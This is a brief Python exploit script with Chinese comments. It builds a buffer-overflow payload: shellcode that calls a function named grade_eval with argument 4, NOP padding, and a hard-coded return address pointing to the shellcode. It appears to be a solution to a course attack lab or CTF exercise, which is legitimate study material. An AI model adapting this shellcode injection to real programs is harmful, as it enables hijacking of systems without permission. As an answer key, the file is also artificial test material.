#!/usr/bin/env python3
import sys, struct

sc  = b"\x6a\x04"                                # push 4
sc += b"\x5f"                                    # pop rdi
sc += b"\x48\xb8" + struct.pack("<Q", 0x401a87)  # movabs rax, grade_eval
sc += b"\xff\xd0"                                # call rax

payload  = sc.ljust(24, b"\x90")                 # 填充到 24 字节
payload += struct.pack("<Q", 0x721000800fd0)     # 返回地址 → shellcode 起点

sys.stdout.buffer.write(payload)